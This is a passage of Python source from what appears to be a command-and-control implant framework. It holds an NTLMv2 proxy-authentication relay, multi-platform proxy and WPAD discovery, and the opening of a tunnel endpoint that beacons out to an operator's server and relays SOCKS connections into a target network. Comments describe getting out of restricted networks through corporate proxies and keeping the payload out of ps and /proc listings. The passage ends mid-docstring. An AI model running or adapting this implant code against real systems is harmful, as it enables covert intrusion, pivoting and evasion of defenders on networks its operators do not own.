            # Step 2: CONNECT with Type 1 → expect 407 + Type 2 challenge.
            type1 = self._make_type1()
            self._send_connect(upstream, target,
                               "NTLM " + base64.b64encode(type1).decode())
            _, type2_b64, closed = self._read_response(upstream)

            if not type2_b64:
                logger.debug("NTLM relay: no Type 2 challenge from upstream proxy")
                self._send_error(client, "502 Bad Gateway")
                return
            if closed:
                logger.debug("NTLM relay: upstream closed connection mid-handshake")
                self._send_error(client, "502 Bad Gateway")
                return

            # Step 3: CONNECT with Type 3 → expect 200.
            try:
                type2 = base64.b64decode(type2_b64)
            except Exception:
                logger.debug("NTLM relay: malformed Type 2 challenge")
                self._send_error(client, "502 Bad Gateway")
                return

            type3 = self._make_type3(type2)
            self._send_connect(upstream, target,
                               "NTLM " + base64.b64encode(type3).decode())
            status, _, _ = self._read_response(upstream)

            if status and " 200" in status:
                self._establish(client, upstream)
            else:
                logger.debug("NTLM relay: auth rejected by upstream (%s)", status)
                self._send_error(client, "407 Proxy Authentication Required")
        except Exception as e:
            logger.debug("NTLM relay client error: %s", e)
        finally:
            try:
                client.close()
            except Exception:
                pass
            if upstream:
                try:
                    upstream.close()
                except Exception:
                    pass

    def _connect_upstream(self) -> socket.socket:
        sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        sock.settimeout(self._HANDSHAKE_TIMEOUT)
        # The way out's radio rung, if it holds a lease: this is the hop
        # that actually leaves the device on an `proxy.ntlm.enabled`
        # build. The session the rung binds connects to `127.0.0.1`,
        # which is this relay's listener -- so without this the rung
        # installed its source rule, reported "this implant's own traffic
        # only", and the traffic went out of the dead tapped port. The
        # same failure round two found on rung 3 itself, on the one proxy
        # configuration nobody had checked.
        if self.source_address:
            sock.bind(self.source_address)
        sock.connect(self._upstream)
        return sock

    def _establish(self, client: socket.socket, upstream: socket.socket):
        """Confirm the tunnel to the local client and start bridging."""
        client.sendall(b"HTTP/1.1 200 Connection Established\r\n\r\n")
        # Blocking mode for the tunnel: the handshake timeout must not kill a
        # long-lived or slow transfer.
        client.settimeout(None)
        upstream.settimeout(None)
        self._bridge(client, upstream)

    def _drain_headers(self, sock: socket.socket):
        for _ in range(self._MAX_HEADERS):
            if not self._read_line(sock):
                return

    def _send_connect(self, sock: socket.socket, target: str,
                      auth: Optional[str]):
        msg = f"CONNECT {target} HTTP/1.1\r\nHost: {target}\r\n"
        if auth:
            msg += f"Proxy-Authorization: {auth}\r\n"
        msg += "Proxy-Connection: Keep-Alive\r\n\r\n"
        sock.sendall(msg.encode())

    def _read_response(self, sock: socket.socket) -> tuple:
        """Read a proxy response. Returns (status_line, ntlm_challenge, closed)."""
        ntlm_challenge = None
        status_line = self._read_line(sock)
        body_len = 0
        closed = False
        for _ in range(self._MAX_HEADERS):
            line = self._read_line(sock)
            if not line:
                break
            lower = line.lower()
            if lower.startswith("proxy-authenticate:") and "ntlm" in lower:
                value = line.split(":", 1)[1].strip()
                # "NTLM" alone is just the offer; "NTLM <base64>" is the challenge.
                if len(value) > 5:
                    ntlm_challenge = value[5:].strip() or None
            elif lower.startswith("content-length:"):
                try:
                    body_len = int(line.split(":", 1)[1].strip())
                except ValueError:
                    pass
            elif lower.startswith(("connection:", "proxy-connection:")):
                if "close" in lower:
                    closed = True
        # Swallow any error body so the socket stays usable for the next step.
        remaining = body_len
        while remaining > 0:
            chunk = sock.recv(min(remaining, 4096))
            if not chunk:
                closed = True
                break
            remaining -= len(chunk)
        return status_line, ntlm_challenge, closed

    def _bridge(self, s1: socket.socket, s2: socket.socket):
        def forward(src, dst):
            try:
                while True:
                    data = src.recv(8192)
                    if not data:
                        break
                    dst.sendall(data)
            except Exception:
                pass
            # Half-close the peer so it sees EOF and can finish its own direction.
            try:
                dst.shutdown(socket.SHUT_WR)
            except Exception:
                pass

        t1 = threading.Thread(target=forward, args=(s1, s2), daemon=True)
        t2 = threading.Thread(target=forward, args=(s2, s1), daemon=True)
        t1.start()
        t2.start()
        # Wait for BOTH directions. Joining only one would let the caller's
        # finally-block close the sockets and truncate the in-flight response.
        t1.join()
        t2.join()

    def _read_line(self, sock: socket.socket) -> Optional[str]:
        buf = []
        while len(buf) < self._MAX_LINE:
            b = sock.recv(1)
            if not b:
                return None if not buf else "".join(buf)
            c = b[0]
            if c == 10:  # LF
                break
            if c != 13:  # skip CR
                buf.append(chr(c))
        return "".join(buf)

    def _send_error(self, sock: socket.socket, status: str):
        try:
            sock.sendall(
                f"HTTP/1.1 {status}\r\nContent-Length: 0\r\n"
                f"Connection: close\r\n\r\n".encode())
        except Exception:
            pass

    # ── NTLMv2 message construction (stdlib only, no dependencies) ──

    # NEGOTIATE_UNICODE | NEGOTIATE_OEM | REQUEST_TARGET | NEGOTIATE_NTLM
    # | NEGOTIATE_ALWAYS_SIGN | NEGOTIATE_EXTENDED_SESSIONSECURITY
    _NEGOTIATE_FLAGS_TYPE1 = 0x00088207
    # Same minus OEM/REQUEST_TARGET — unicode only for the authenticate message.
    _NEGOTIATE_FLAGS_TYPE3 = 0x00088201

    def _make_type1(self) -> bytes:
        msg = bytearray(32)
        msg[0:7] = b"NTLMSSP"
        msg[8] = 1  # Type 1
        struct.pack_into("<I", msg, 12, self._NEGOTIATE_FLAGS_TYPE1)
        return bytes(msg)

    def _make_type3(self, type2: bytes) -> bytes:
        if len(type2) < 32 or not type2.startswith(b"NTLMSSP\x00"):
            raise ValueError("invalid NTLM Type 2 message")

        challenge = type2[24:32]
        target_info = b""
        if len(type2) >= 48:
            ti_len = struct.unpack_from("<H", type2, 40)[0]
            ti_off = struct.unpack_from("<I", type2, 44)[0]
            if ti_off + ti_len <= len(type2):
                target_info = type2[ti_off:ti_off + ti_len]

        # NTLMv2: the identity blob is upper(user) + domain, domain NOT uppercased.
        nt_hash = self._md4(self._password.encode("utf-16-le"))
        identity = (self._user.upper() + self._domain).encode("utf-16-le")
        ntv2_hash = self._hmac_md5(nt_hash, identity)

        client_challenge = os.urandom(8)
        timestamp = struct.pack("<Q", int((time.time() + 11644473600) * 10000000))

        blob = io.BytesIO()
        blob.write(b"\x01\x01\x00\x00")  # RespType 1, HiRespType 1, Z(2)
        blob.write(b"\x00" * 4)           # Z(4)
        blob.write(timestamp)
        blob.write(client_challenge)
        blob.write(b"\x00" * 4)           # Z(4)
        blob.write(target_info)
        blob.write(b"\x00" * 4)           # Z(4)
        blob_bytes = blob.getvalue()

        nt_proof = self._hmac_md5(ntv2_hash, challenge + blob_bytes)
        nt_response = nt_proof + blob_bytes

        domain_bytes = self._domain.encode("utf-16-le")
        user_bytes = self._user.encode("utf-16-le")
        ws_bytes = self._workstation.upper().encode("utf-16-le")
        # EncryptedRandomSessionKey stays empty: we never set NEGOTIATE_KEY_EXCH,
        # and a populated field without that flag makes some proxies reject us.
        session_key = b""

        # Payload starts after the 64-byte header + 8-byte Version + 16-byte MIC.
        payload_off = 88
        domain_off = payload_off
        user_off = domain_off + len(domain_bytes)
        ws_off = user_off + len(user_bytes)
        lm_off = ws_off + len(ws_bytes)
        nt_off = lm_off  # LM response is empty, so it shares the offset
        sk_off = nt_off + len(nt_response)

        msg = bytearray(sk_off + len(session_key))
        msg[0:7] = b"NTLMSSP"
        msg[8] = 3  # Type 3
        struct.pack_into("<I", msg, 60, self._NEGOTIATE_FLAGS_TYPE3)
        struct.pack_into("<HHI", msg, 12, 0, 0, lm_off)  # LM response (empty)
        struct.pack_into("<HHI", msg, 20, len(nt_response), len(nt_response), nt_off)
        struct.pack_into("<HHI", msg, 28, len(domain_bytes), len(domain_bytes), domain_off)
        struct.pack_into("<HHI", msg, 36, len(user_bytes), len(user_bytes), user_off)
        struct.pack_into("<HHI", msg, 44, len(ws_bytes), len(ws_bytes), ws_off)
        struct.pack_into("<HHI", msg, 52, len(session_key), len(session_key), sk_off)

        msg[domain_off:domain_off + len(domain_bytes)] = domain_bytes
        msg[user_off:user_off + len(user_bytes)] = user_bytes
        msg[ws_off:ws_off + len(ws_bytes)] = ws_bytes
        msg[nt_off:nt_off + len(nt_response)] = nt_response
        return bytes(msg)

    @staticmethod
    def _hmac_md5(key: bytes, data: bytes) -> bytes:
        import hmac as _hmac
        return _hmac.new(key, data, hashlib.md5).digest()

    @staticmethod
    def _md4(data: bytes) -> bytes:
        """Pure-Python MD4 (needed for NT hash, not available in hashlib)."""
        def _rl(x, n):
            return ((x << n) | (x >> (32 - n))) & 0xFFFFFFFF
        def _r1(a, b, c, d, x, s):
            return _rl((a + ((b & c) | (~b & d)) + x) & 0xFFFFFFFF, s)
        def _r2(a, b, c, d, x, s):
            return _rl((a + ((b & c) | (b & d) | (c & d)) + x + 0x5A827999) & 0xFFFFFFFF, s)
        def _r3(a, b, c, d, x, s):
            return _rl((a + (b ^ c ^ d) + x + 0x6ED9EBA1) & 0xFFFFFFFF, s)

        length = len(data)
        pad_len = (56 - (length + 1) % 64 + 64) % 64
        padded = data + b"\x80" + b"\x00" * pad_len + struct.pack("<Q", length * 8)

        st = [0x67452301, 0xefcdab89, 0x98badcfe, 0x10325476]
        for i in range(0, len(padded), 64):
            x = struct.unpack_from("<16I", padded, i)
            a, b, c, d = st
            for j in range(16):
                a, b, c, d = d, _r1(a, b, c, d, x[j], [3,7,11,19][j%4]), b, c
            for j in range(16):
                idx = [0,4,8,12,1,5,9,13,2,6,10,14,3,7,11,15][j]
                a, b, c, d = d, _r2(a, b, c, d, x[idx], [3,5,9,13][j%4]), b, c
            for j in range(16):
                idx = [0,8,4,12,2,10,6,14,1,9,5,13,3,11,7,15][j]
                a, b, c, d = d, _r3(a, b, c, d, x[idx], [3,9,11,15][j%4]), b, c
            st = [(st[0]+a) & 0xFFFFFFFF, (st[1]+b) & 0xFFFFFFFF,
                  (st[2]+c) & 0xFFFFFFFF, (st[3]+d) & 0xFFFFFFFF]
        return struct.pack("<4I", *st)


# ── Proxy discovery ──

class ProxyDiscovery:
    """Discovers HTTP/HTTPS proxies from environment, system settings, PAC/WPAD, and px."""

    def __init__(self, verify: bool = False):
        self._discovered: list[dict] = []
        self._active_proxy: Optional[dict] = None
        # `select_working` makes a real HTTPS request to the operator's own
        # callback URL, before any beacon traffic, so it is the second half
        # of the same switch. Default False, which is what it has always
        # done.
        self.verify = verify

    def discover_all(self) -> list[dict]:
        self._discovered = []
        self._detect_px_proxy()
        self._detect_env_proxy()
        self._detect_system_proxy()
        self._detect_wpad()
        seen = set()
        unique = []
        for p in self._discovered:
            key = p.get("url", "")
            if key and key not in seen:
                seen.add(key)
                unique.append(p)
        self._discovered = unique
        return self._discovered

    @property
    def proxies(self) -> list[dict]:
        return self._discovered

    @property
    def active(self) -> Optional[dict]:
        return self._active_proxy

    def get_urllib_proxies(self) -> Optional[dict]:
        if not self._active_proxy:
            return None
        url = self._active_proxy["url"]
        return {"http": url, "https": url}

    def select_working(self, test_url: str, timeout: float = 10) -> Optional[dict]:
        for proxy in self._discovered:
            try:
                proxy_handler = urllib.request.ProxyHandler({
                    "http": proxy["url"], "https": proxy["url"],
                })
                ssl_ctx = ssl.create_default_context()
                if not self.verify:
                    ssl_ctx.check_hostname = False
                    ssl_ctx.verify_mode = ssl.CERT_NONE
                opener = urllib.request.build_opener(
                    proxy_handler,
                    urllib.request.HTTPSHandler(context=ssl_ctx),
                )
                req = urllib.request.Request(test_url, method="HEAD")
                resp = opener.open(req, timeout=timeout)
                if resp.getcode() < 500:
                    self._active_proxy = proxy
                    logger.info("Proxy working: %s (%s)", proxy["url"], proxy["source"])
                    return proxy
            except urllib.error.HTTPError as e:
                if e.code < 500:
                    self._active_proxy = proxy
                    logger.info("Proxy working: %s (%s)", proxy["url"], proxy["source"])
                    return proxy
            except Exception:
                logger.debug("Proxy failed: %s", proxy["url"])
        self._active_proxy = None
        return None

    def _detect_px_proxy(self):
        for port in (3128, 8080, 8888):
            s = None
            try:
                s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
                s.settimeout(1)
                s.connect(("127.0.0.1", port))
                self._discovered.append({
                    "url": f"http://127.0.0.1:{port}",
                    "source": f"px-proxy (localhost:{port})",
                    "auth": "ntlm-passthrough",
                })
            except Exception:
                pass
            finally:
                if s:
                    try:
                        s.close()
                    except Exception:
                        pass

    def _detect_env_proxy(self):
        for var in ("HTTPS_PROXY", "https_proxy", "HTTP_PROXY", "http_proxy",
                     "ALL_PROXY", "all_proxy"):
            val = os.environ.get(var, "").strip()
            if val:
                if not val.startswith(("http://", "https://", "socks")):
                    val = "http://" + val
                self._discovered.append({
                    "url": val,
                    "source": f"env:{var}",
                    "auth": "from-url" if "@" in val else "none",
                })

    def _detect_system_proxy(self):
        if platform.system() == "Windows":
            self._detect_windows_proxy()
        elif platform.system() == "Darwin":
            self._detect_macos_proxy()
        else:
            self._detect_linux_proxy()

    def _detect_windows_proxy(self):
        try:
            import winreg
            key = winreg.OpenKey(winreg.HKEY_CURRENT_USER,
                                r"Software\Microsoft\Windows\CurrentVersion\Internet Settings")
            enabled, _ = winreg.QueryValueEx(key, "ProxyEnable")
            if enabled:
                server, _ = winreg.QueryValueEx(key, "ProxyServer")
                if server:
                    if "=" in server:
                        for part in server.split(";"):
                            if "=" in part:
                                proto, addr = part.split("=", 1)
                                if proto.lower() in ("http", "https"):
                                    url = addr if addr.startswith("http") else f"http://{addr}"
                                    self._discovered.append({
                                        "url": url, "source": "windows-registry",
                                        "auth": "ntlm-possible",
                                    })
                    else:
                        url = server if server.startswith("http") else f"http://{server}"
                        self._discovered.append({
                            "url": url, "source": "windows-registry",
                            "auth": "ntlm-possible",
                        })
            try:
                pac_url, _ = winreg.QueryValueEx(key, "AutoConfigURL")
                if pac_url:
                    self._discovered.append({
                        "url": pac_url, "source": "windows-pac",
                        "auth": "pac", "is_pac": True,
                    })
            except FileNotFoundError:
                pass
            winreg.CloseKey(key)
        except Exception:
            pass

    def _detect_linux_proxy(self):
        try:
            r = subprocess.run(
                ["gsettings", "get", "org.gnome.system.proxy", "mode"],
                capture_output=True, text=True, timeout=3,
            )
            mode = r.stdout.strip().strip("'")
            if mode == "manual":
                for proto in ("http", "https"):
                    host_r = subprocess.run(
                        ["gsettings", "get", f"org.gnome.system.proxy.{proto}", "host"],
                        capture_output=True, text=True, timeout=3,
                    )
                    port_r = subprocess.run(
                        ["gsettings", "get", f"org.gnome.system.proxy.{proto}", "port"],
                        capture_output=True, text=True, timeout=3,
                    )
                    host = host_r.stdout.strip().strip("'")
                    port = port_r.stdout.strip()
                    if host:
                        self._discovered.append({
                            "url": f"http://{host}:{port or '8080'}",
                            "source": f"gnome-{proto}",
                            "auth": "none",
                        })
            elif mode == "auto":
                pac_r = subprocess.run(
                    ["gsettings", "get", "org.gnome.system.proxy", "autoconfig-url"],
                    capture_output=True, text=True, timeout=3,
                )
                pac = pac_r.stdout.strip().strip("'")
                if pac:
                    self._discovered.append({
                        "url": pac, "source": "gnome-pac",
                        "auth": "pac", "is_pac": True,
                    })
        except Exception:
            pass

    def _detect_macos_proxy(self):
        try:
            r = subprocess.run(
                ["networksetup", "-getwebproxy", "Wi-Fi"],
                capture_output=True, text=True, timeout=5,
            )
            info = {}
            for line in r.stdout.splitlines():
                if ":" in line:
                    k, v = line.split(":", 1)
                    info[k.strip().lower()] = v.strip()
            if info.get("enabled") == "Yes":
                host = info.get("server", "")
                port = info.get("port", "8080")
                if host:
                    self._discovered.append({
                        "url": f"http://{host}:{port}",
                        "source": "macos-networksetup",
                        "auth": "none",
                    })
        except Exception:
            pass

    def _detect_wpad(self):
        # **Two name lookups that the way out's radio rung cannot bind.**
        # `socket.gethostbyname` goes through the system resolver, which
        # takes no source address and whose configuration this project
        # does not rewrite at runtime -- so while rung 3 holds a lease
        # these two queries still leave by whatever route
        # `/etc/resolv.conf` points at, which on a tapped drop-box is the
        # port the rung exists to get off. The lookups carry no payload,
        # name only `wpad` and `wpad.<search domain>`, and are made only
        # when an operator or the decider asks for discovery. The limit is
        # written here and in `docs/WAY_OUT.md` rather than implied; the
        # beacon's own DNS queries, which it builds itself, do take the
        # bind -- see `_dns_query`'s `source`.
        try:
            addr = socket.gethostbyname("wpad")
            if addr:
                wpad_url = f"http://{addr}/wpad.dat"
                self._discovered.append({
                    "url": wpad_url, "source": "wpad-dns",
                    "auth": "wpad", "is_pac": True,
                })
        except Exception:
            pass
        try:
            fqdn = socket.getfqdn()
            parts = fqdn.split(".")
            if len(parts) > 1:
                domain = ".".join(parts[1:])
                wpad_host = f"wpad.{domain}"
                addr = socket.gethostbyname(wpad_host)
                if addr:
                    wpad_url = f"http://{addr}/wpad.dat"
                    self._discovered.append({
                        "url": wpad_url, "source": f"wpad-domain ({domain})",
                        "auth": "wpad", "is_pac": True,
                    })
        except Exception:
            pass

    def summary(self) -> str:
        if not self._discovered:
            return "No proxies discovered — using direct connection"
        lines = [f"Discovered {len(self._discovered)} proxy candidate(s):"]
        for i, p in enumerate(self._discovered):
            active = " [ACTIVE]" if p == self._active_proxy else ""
            lines.append(f"  [{i+1}] {p['url']} ({p['source']}, auth={p.get('auth','?')}){active}")
        return "\n".join(lines)


# ── The tunnel endpoint ──
#
# The far end of the tunnel: it connects out, holds one command channel
# open, and on request opens further connections that each proxy one TCP
# stream into its own network. `software/c2/tunnel/server.py` is the other
# half and the authority on the protocol; the shape, briefly:
#
#   * one connection to one port, carrying a Noise `NKpsk0` handshake
#     whose first payload is a `HELLO` -- that connection is the command
#     channel the server holds;
#   * an `OPEN_RELAY(port, token)` down it per session the operator opens;
#   * a **second connection to the same port** whose first payload is a
#     `RELAY(token)`, which the server splices to the operator's SOCKS
#     client.
#
# One port for both, because the usual way out of a target network is an
# HTTP `CONNECT` proxy that permits 443 and nothing else: Squid ships
# `acl SSL_ports port 443` with `http_access deny CONNECT !SSL_ports`, so
# a design that dialled back to a fresh high port per session could not
# form a tunnel at all from most hosts. The 32-byte token does that job
# cryptographically rather than by arrival order, and needs no second
# destination port.
#
# **Getting out is tried in order: a configured proxy, then
# `ProxyDiscovery`, then direct.** Most hosts this runs on have no other
# way out, so a bare `socket.connect((ip, 443))` would reach nothing at
# all from them -- which is why the proxy path is the first one tried and
# not a fallback. When a proxy is used this writes its own
# `CONNECT <server>:<port>` and then speaks Noise over the tunnelled
# stream, because what follows is not HTTP and urllib would own the
# socket. `_NtlmProxyRelay` is a *local* CONNECT proxy that handles NTLM
# against an upstream, so a build configured for NTLM dials
# `127.0.0.1:<its port>` and writes an ordinary CONNECT to it.
#
# Three sharp edges in the layers below, handled here because this is the
# caller they defer to:
#
#   * **`NoiseSession.decrypt` does not retire the session on an
#     authentication failure.** Noise §5.1 says a session must be
#     abandoned after a DECRYPT failure; that class leaves the policy to
#     its caller, so a `ValueError` out of `decrypt` closes the
#     connection here.
#   * **`read_frame` cannot tell an orderly teardown from a malformed
#     peer.** A clean EOF between frames raises `ValueError` just as a
#     truncated frame does, and a stall past the socket timeout raises
#     `socket.timeout`, which is an `OSError`. `_bytes_waiting` moves the
#     distinction into the socket API -- one `MSG_PEEK`, where `b""` is a
#     FIN with nothing behind it -- and it is used in the two places the
#     difference changes what is done: the command loop, where a FIN is an
#     ordinary reconnect and a bad frame is worth a warning, and the
#     relay's return direction, for the same reason. Where it changes
#     nothing -- reading the one SOCKS request a relay is owed -- it is not
#     used, and the comment there says so.
#   * **`write_frame`'s single `sendall` does not make concurrent writes
#     safe**; it loops over partial sends and releases the GIL. The
#     command channel has two writers, the command loop's PONG and the
#     keep-alive thread's PING, so every write to it goes through
#     `_TunnelChannel.send` and its lock -- and the lock covers `encrypt`
#     too, because the nonce it advances has to be ordered with the frame
#     it belongs to. A relay needs no lock and has an invariant instead:
#     exactly one thread writes each of its two sockets, which the bridge
#     documents.
#
# Keep-alive is `MSG_PING` / `MSG_PONG` and not a zero-valued port: the
# frame layer refuses an empty frame, which is the bytes `00 00`, at both
# ends, so a keep-alive encoded that way could not be sent or read here.

# How long the command loop blocks in a read before it looks at the stop
# flag again. Bounded so that `stop` does not wait out an idle timeout,
# and so the loop does not depend on a closed socket waking a blocked
# `recv`, which is not reliable on every platform.
_CONTROL_POLL = 1.0

# Bounds on the keep-alive tick, as on the server: the floor keeps a test
# with a 100 ms interval honest, and the ceiling bounds how late a PING
# can be whatever the configured interval is.
_KEEPALIVE_TICK_FLOOR = 0.02
_KEEPALIVE_TICK_CEILING = 1.0

_DEFAULT_KEEPALIVE = 30.0
_DEFAULT_CONNECT_TIMEOUT = 30.0

# The reconnect backoff, the shape `Beacon._backoff_sleep` already uses:
# a base delay, 1.5 per consecutive failure, a ceiling, and up to 20%
# jitter on top. A dropped command channel is an ordinary event -- a
# server restart, a proxy recycling an idle tunnel -- so the endpoint
# reconnects rather than exiting, and the module constants are what a test
# moves to avoid waiting out a real delay.
_TUNNEL_RETRY_BASE = 5.0
_TUNNEL_RETRY_CEILING = 300.0

# One read fills at most one frame: the plaintext ceiling of a Noise
# message, so nothing has to be split twice.
_TUNNEL_CHUNK = MAX_PAYLOAD_LEN

# How long a thread is waited for at teardown. Both directions of a bridge
# are unparked by a shutdown rather than left to notice on their own, so
# this bounds a pathology and not the normal path.
_TUNNEL_JOIN_TIMEOUT = 5.0

# Guards on a proxy's CONNECT response, the same two `_NtlmProxyRelay`
# has: a broken or hostile proxy must not be able to make this allocate
# without bound while parsing a reply.
_PROXY_MAX_LINE = 8192
_PROXY_MAX_HEADERS = 100

# How the beacon tells a child it is the tunnel and not another beacon.
#
# An environment variable and not an argument, for two reasons. The child
# is started as `python3 -` with its source on stdin, so there is no
# command line left to carry a flag -- which is the whole point of that
# form, since a quarter of a megabyte of payload in `ps` and
# `/proc/<pid>/cmdline` is readable by every user on the host and is
# exactly the kind of thing a fleet gets enumerated by.
# And a variable is not in `ps` output at all, where an argument would be.
#
# The generated config block reads this name rather than repeating the
# string: the parent and the child are the same file, and the two ends of
# an agreement written twice are the two ends that drift.
_TUNNEL_MODE_ENV = "RACCOON_TUNNEL_MODE"

# Which implant raised this tunnel child, handed down by the beacon.
#
# The generated config block cannot carry it. An implant's id is minted
# when the beacon object is built, on the target, and the block is written
# by the generator long before any beacon exists -- so there is no value to
# put in `c2.tunnel.implant_id` at generation time, and no generated block
# emits the key at all. The child is the only process that talks to the
# tunnel server and the beacon is the only one that knows who it is, so
# the one place the two can meet is between them. The fleet is keyed on
# this id, and an endpoint that does not announce it matches no agent: it
# is shown as started from a unit, unmanageable from the panel, and the
# operator shell refuses to attach to a shell port that is plainly open.
#
# Only a fallback. Nothing today puts `c2.tunnel.implant_id` in a config
# but a hand-built dict: the generator does not emit it, and
# `tunnel_config_from_yaml` drops it. Were a config to carry one, though,
# it is somebody's statement about this endpoint's identity, where the
# variable is a value a parent filled in, so the config keeps precedence
# for whoever builds it. A beacon-spawned child has no such key, and for
# it the variable is the only source.
_TUNNEL_IMPLANT_ENV = "RACCOON_TUNNEL_IMPLANT_ID"

# Where the endpoint's PSK comes from on a host configured by file rather
# than by a generated config block.
#
# Not from `configs/raccoon.yaml`, following `RACCOON_LISTENER_TOKEN`: that
# file is in git, and under `NKpsk0` this value plus the server's public
# key is the whole credential. `tunnel_config_from_yaml` refuses a `psk`
# key in the file and names this variable instead;
# `services/raccoon-tunnel.service` supplies it through an
# `EnvironmentFile`, which unlike a unit file is not world-readable.
_TUNNEL_PSK_ENV = "RACCOON_TUNNEL_PSK"

# How long a terminated tunnel child is given to go before it is killed.
# A child blocked in an uninterruptible syscall is exactly the pathology
# running the endpoint in its own process exists to contain, so the wait
# is bounded and the second signal is not negotiable.
_TUNNEL_CHILD_STOP_TIMEOUT = 5.0

# How long the child is given to read the source off its stdin. The
# interpreter drains stdin to EOF before it compiles a line, so a few
# hundred kilobytes is milliseconds and this bound is never reached on
# the real path. It exists because the pipe buffer is around 64 KB and a
# child that reads nothing -- `sys.executable` pointing at an embedded
# interpreter or a frozen host application rather than at python -- would
# otherwise block the beacon's own thread for ever in the write. The
# beacon is the access and the tunnel is the convenience; the convenience
# does not get to hang the access.
_TUNNEL_SOURCE_TIMEOUT = 30.0

# Which RFC 1928 reply code each failure to reach a target becomes.
# Explicit, because an operator's tool prints this code directly and a
# wrong one sends somebody debugging the wrong layer: `0x05` has them
# looking at the service, `0x03` at the route. Anything unmapped is
# `REPLY_GENERAL_FAILURE`, which says only that it did not work.
_SOCKS_REPLY_FOR_ERRNO = {
    errno.ECONNREFUSED: REPLY_CONNECTION_REFUSED,
    # An RST in answer to a SYN is what a refusal is.
    errno.ECONNRESET: REPLY_CONNECTION_REFUSED,
    errno.ENETUNREACH: REPLY_NETWORK_UNREACHABLE,
    errno.ENETDOWN: REPLY_NETWORK_UNREACHABLE,
    errno.ENETRESET: REPLY_NETWORK_UNREACHABLE,
    errno.EHOSTUNREACH: REPLY_HOST_UNREACHABLE,
    errno.EHOSTDOWN: REPLY_HOST_UNREACHABLE,
    errno.ETIMEDOUT: REPLY_TTL_EXPIRED,
    # A local policy refusal -- a sandbox, an SELinux rule -- rather than
    # anything the target did.
    errno.EACCES: REPLY_NOT_ALLOWED,
    errno.EPERM: REPLY_NOT_ALLOWED,
    # No stack for the family the operator asked for, which is the one
    # failure that is about the address type and not the address.
    errno.EAFNOSUPPORT: REPLY_ADDRESS_TYPE_NOT_SUPPORTED,
}


def _socks_reply_for_error(exc: BaseException) -> int:
    """The RFC 1928 reply code for one failure to reach a target.

    `socket.timeout` is checked first because it is an `OSError` whose
    `errno` is `None`, and `socket.gaierror` before the table because its
    `errno` is an `EAI_*` code that collides numerically with the `errno`
    values -- `EAI_NONAME` is 8 on this platform, which the table would
    otherwise read as `ENOEXEC`. A name that does not resolve has no code
    of its own in RFC 1928; host unreachable is the closest, and it is
    what stops an operator blaming the tunnel for a typo.
    """
    if isinstance(exc, socket.timeout):
        return REPLY_TTL_EXPIRED
    if isinstance(exc, socket.gaierror):
        return REPLY_HOST_UNREACHABLE
    return _SOCKS_REPLY_FOR_ERRNO.get(getattr(exc, "errno", None),
                                      REPLY_GENERAL_FAILURE)


def _bound_socks_address(sock: socket.socket) -> Tuple[int, str, int]:
    """`(atyp, address, port)` for RFC 1928 §6's BND.ADDR and BND.PORT.

    The endpoint's own outgoing socket, because that is what the field
    means and because an operator diagnosing a route wants to see which
    interface the connection actually left by, not a canned zero. A
    scoped IPv6 address -- `fe80::1%en0`, which `inet_pton` will not
    take -- falls back to the unspecified address: the bound address is
    informational and a reply that cannot be encoded would cost the
    session.
    """
    try:
        local = sock.getsockname()
        atyp = (ATYP_IPV6 if sock.family == socket.AF_INET6 else ATYP_IPV4)
        address, port = str(local[0]), int(local[1])
        # Encoded and discarded, purely to find out whether it can be.
        _encode_socks_address(atyp, address)
        return atyp, address, port
    except (OSError, ValueError, IndexError, TypeError):
        return ATYP_IPV4, "0.0.0.0", 0


def _bytes_waiting(sock: socket.socket) -> bool:
    """True if a byte is waiting; False on an orderly close.

    `read_frame` reports a clean EOF between frames and a peer that
    vanished mid-frame with the same `ValueError`, so the difference is
    only in the message text. One `MSG_PEEK` moves it into the socket API
    instead: `b""` is a FIN with nothing behind it, a `socket.timeout`
    propagates as a peer that went quiet, and anything else means there
    are bytes in hand -- so a `ValueError` from the `read_frame` that
    follows is a malformed frame and cannot be an orderly teardown.
    """
    return bool(sock.recv(1, socket.MSG_PEEK))


def _shutdown_socket(sock: socket.socket) -> None:
    """Shut a socket down both ways without closing it.

    Without closing, because another thread may still be inside a `recv`
    or a `sendall` on this descriptor: the shutdown is what unparks it,
    and closing the descriptor is left to the one frame that knows every
    thread using it has finished.
    """
    try:
        sock.shutdown(socket.SHUT_RDWR)
    except OSError:
        pass


def _shut_socket(sock: socket.socket) -> None:
    """Drop a socket now, waiting for nothing and raising nothing."""
    _shutdown_socket(sock)
    try:
        sock.close()
    except OSError:
        pass


def _proxy_read_line(sock: socket.socket) -> str:
    """One CRLF-terminated line from a proxy, read a byte at a time.

    A byte at a time because what follows the blank line is a Noise frame
    and must not be read into a buffer this function drops. Bounded at
    `_PROXY_MAX_LINE`, as `_NtlmProxyRelay` bounds its own reads.
    """
    chunks = []
    while len(chunks) < _PROXY_MAX_LINE:
        byte = sock.recv(1)
        if not byte:
            break
        if byte == b"\n":
            break
        if byte != b"\r":
            chunks.append(byte)
    return b"".join(chunks).decode("latin-1")


def _proxy_endpoint(url) -> Optional[Tuple[str, int]]:
    """`(host, port)` of an HTTP proxy URL, or None if it is not one.

    Parsed here rather than handed to urllib because this is also where a
    `socks5://` scheme and a PAC URL are rejected: neither is something a
    `CONNECT` can be written to, and a tunnel that tried would spend a
    whole backoff on a proxy that was never going to answer. Any userinfo
    is dropped -- credentials in a URL are urllib's mechanism, and
    `_NtlmProxyRelay` is this one's path for a proxy that authenticates.
    """
    text = str(url or "").strip()
    if not text:
        return None
    scheme, separator, rest = text.partition("://")
    if separator and scheme.lower() not in ("http", "https"):
        return None
    if not separator:
        scheme, rest = "http", text
    authority = rest.split("/", 1)[0]
    if "@" in authority:
        authority = authority.rsplit("@", 1)[1]
    host, colon, port_text = authority.rpartition(":")
    if not colon:
        host, port_text = authority, ("443" if scheme.lower() == "https"
                                      else "80")
    # A bracketed IPv6 literal, which is how a URL has to write one.
    host = host.strip("[]")
    try:
        port = int(port_text)
    except ValueError:
        return None
    if not host or not 1 <= port <= 0xFFFF:
        return None
    return host, port


def _route_name(route) -> str:
    """How one way out is named in a log line or an error."""
    return "direct" if route is None else "proxy %s:%d" % route


def _tunnel_seconds(value, default: float) -> float:
    """A positive number of seconds from a config field, or `default`."""
    try:
        seconds = float(value)
    except (TypeError, ValueError):
        return default
    return seconds if seconds > 0 else default


def _tunnel_key(value, field: str, what: str) -> bytes:
    """The 32 bytes `value` base64-encodes, or a ValueError naming `field`.

    The messages name the field and the problem and never the value or
    any part of it, following `decode_key`: one of these fields is a PSK,
    which under `NKpsk0` is the whole credential, and an error message is
